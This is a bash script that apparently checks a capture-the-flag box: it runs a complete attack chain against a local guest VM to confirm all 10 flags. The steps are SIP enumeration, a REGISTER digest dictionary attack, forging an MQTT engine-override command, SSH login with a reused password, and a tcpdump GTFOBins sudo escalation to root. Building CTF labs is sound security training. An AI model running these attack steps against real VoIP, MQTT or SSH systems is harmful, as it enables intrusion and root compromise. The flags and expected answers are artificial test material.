#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH as ctfbuilder, standing
# in for "the player's own attacking machine") for the SIP/RTP/MQTT
# steps, and a direct SSH connection to the guest's forwarded port 22
# (as voipops, using the real cracked/reused password) for the
# foothold + privilege-escalation steps.
#
# Every step below exercises the box's real services for real: a real
# chan_sip REGISTER digest-auth dictionary attack against a real
# Asterisk registrar, a real inbound call answered and negotiated over
# real RTP with real RFC4733 DTMF events decoded off the wire, a real
# publish to a real no-ACL mosquitto broker, and a real SSH login +
# sudo/GTFOBins (tcpdump) root escalation. Nothing here is simulated.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2220
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
SCP() { scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'fathomline-legendary-shiptoshore:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Attacker-side prerequisites (ctfbuilder standing in for the player's own box) =="
SSH "command -v python3 >/dev/null 2>&1" || { echo "python3 missing on guest?" >&2; exit 1; }
SCP scripts/sip_verify_tool.py ../docker/wordlist-shiptoshore.txt "$HOST:/tmp/"

echo "== Flag 1: SIP OPTIONS banner grab (svmap-style) =="
BANNER=$(SSH "python3 /tmp/sip_verify_tool.py banner 127.0.0.1 5060")
echo "banner: $BANNER"
F1=$(echo "$BANNER" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"

echo "== Flag 2: REGISTER extension enumeration realm leak (svwar-style) =="
REALM=$(SSH "python3 /tmp/sip_verify_tool.py realm 127.0.0.1 5060 1002")
echo "realm: $REALM"
F2=$(echo "$REALM" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 3: real REGISTER digest dictionary attack (svcrack-style) against 1002 =="
CRACKED=$(SSH "python3 /tmp/sip_verify_tool.py crack 127.0.0.1 5060 1002 /tmp/wordlist-shiptoshore.txt")
echo "cracked password: $CRACKED"
if [ "$CRACKED" != "fathom2024" ]; then
    echo "Dictionary attack did not recover the expected weak password." >&2
    exit 1
fi

F3=0
for i in $(seq 1 15); do
    OUT=$(SSH "mosquitto_sub -h 127.0.0.1 -p 1883 -t fathomline/vessel/4471/ops/sip-alert -C 1 -W 2" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F3="$OUT"; break; fi
done
check 3 "$F3"

echo "== Flags 4-5: real inbound call (scheduled shore-dispatch job), real RTP, real RFC4733 DTMF =="
echo "   (waiting up to ~75s for the scheduled dispatch call to reach our registered softphone)"
CALL_OUT=$(SSH "python3 /tmp/sip_verify_tool.py listen-call 127.0.0.1 5060 1002 fathom2024 127.0.0.1 75")
echo "$CALL_OUT"
F4=$(echo "$CALL_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"
PIN=$(echo "$CALL_OUT" | grep '^DTMF=' | cut -d= -f2)
echo "decoded DTMF PIN: $PIN"
if [ -z "$PIN" ] || [ "${#PIN}" -lt 4 ]; then
    echo "DTMF decode produced no usable PIN." >&2
    exit 1
fi

F5=0
for i in $(seq 1 15); do
    OUT=$(SSH "mosquitto_sub -h 127.0.0.1 -p 1883 -t fathomline/vessel/4471/ops/dtmf-alert -C 1 -W 2" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F5="$OUT"; break; fi
done
check 5 "$F5"

echo "== Flag 6: no-ACL MQTT broker -- retained recon leak =="
F6_RAW=$(SSH "mosquitto_sub -h 127.0.0.1 -p 1883 -t fathomline/vessel/4471/ops/notice -C 1 -W 5")
F6=$(echo "$F6_RAW" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 6 "$F6"

echo "== Flag 7: forging an 'authorized' engine-override command with the decoded PIN =="
SSH "mosquitto_pub -h 127.0.0.1 -p 1883 -t fathomline/vessel/4471/engine/override -m '{\"cmd\":\"override_release\",\"pin\":\"${PIN}\"}'"
F7=0
for i in $(seq 1 15); do
    OUT=$(SSH "mosquitto_sub -h 127.0.0.1 -p 1883 -t fathomline/vessel/4471/ops/ack -C 1 -W 2" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F7="$OUT"; break; fi
done
check 7 "$F7"

echo "== Flags 8-9: real SSH foothold as voipops, using the password reused from SIP/1002 =="
rm -f /tmp/sts-verify-session.out
( timeout 25 sshpass -p fathom2024 ssh -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
    voipops@127.0.0.1 "echo FLAG8START; cat user.txt; echo FLAG9START; cat notes.txt" \
    > /tmp/sts-verify-session.out 2>/tmp/sts-verify-session.err )
SESSION_OUT=$(cat /tmp/sts-verify-session.out)
if [ -z "$SESSION_OUT" ]; then
    echo "voipops SSH session produced no output:" >&2
    cat /tmp/sts-verify-session.err >&2 || true
    exit 1
fi
F8=$(echo "$SESSION_OUT" | sed -n '/FLAG8START/,/FLAG9START/p' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"
F9=$(echo "$SESSION_OUT" | sed -n '/FLAG9START/,$p' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"

echo "== Flag 10: real 'tcpdump' GTFOBins privesc (passwordless sudo) =="
# Payload is base64-encoded on the host so no quote characters ever have to
# be nested across the local-shell / SSH / remote-shell boundary (see the
# box's hard constraints -- pre-encode instead of nesting quotes).
PAYLOAD_B64=$(python3 -c "import base64; print(base64.b64encode(b'id; cat /root/root.txt').decode())")
REMOTE_CMD="echo ${PAYLOAD_B64} | base64 -d > /tmp/sts-gtfo.sh; chmod +x /tmp/sts-gtfo.sh; sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/sts-gtfo.sh -Z root & SUDO_PID=\$!; sleep 2; ping -c1 127.0.0.1 >/dev/null 2>&1 || true; sleep 2; cat /tmp/sts-gtfo.sh.out 2>/dev/null; wait \$SUDO_PID 2>/dev/null; rm -f /tmp/sts-gtfo.sh /tmp/sts-gtfo.sh.out; true"
ROOT_OUT=$(timeout 25 sshpass -p fathom2024 ssh -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
    voipops@127.0.0.1 "$REMOTE_CMD")
echo "$ROOT_OUT"
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | tail -1)
check 10 "$F10"

echo "== Confirming voipops genuinely has no broader sudo rights =="
timeout 15 sshpass -p fathom2024 ssh -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
    voipops@127.0.0.1 "sudo -l" 2>/dev/null || true

echo "== Cleanup =="
SSH "rm -f /tmp/sip_verify_tool.py /tmp/wordlist-shiptoshore.txt" 2>/dev/null || true
rm -f /tmp/sts-verify-session.out /tmp/sts-verify-session.err

echo
echo "All 10 flags verified end-to-end: real SIP enumeration + a real REGISTER"
echo "digest dictionary attack, a real inbound call with real RFC4733 DTMF over"
echo "real RTP, a real no-ACL MQTT pivot, and a real SSH + sudo/GTFOBins root"
echo "escalation."
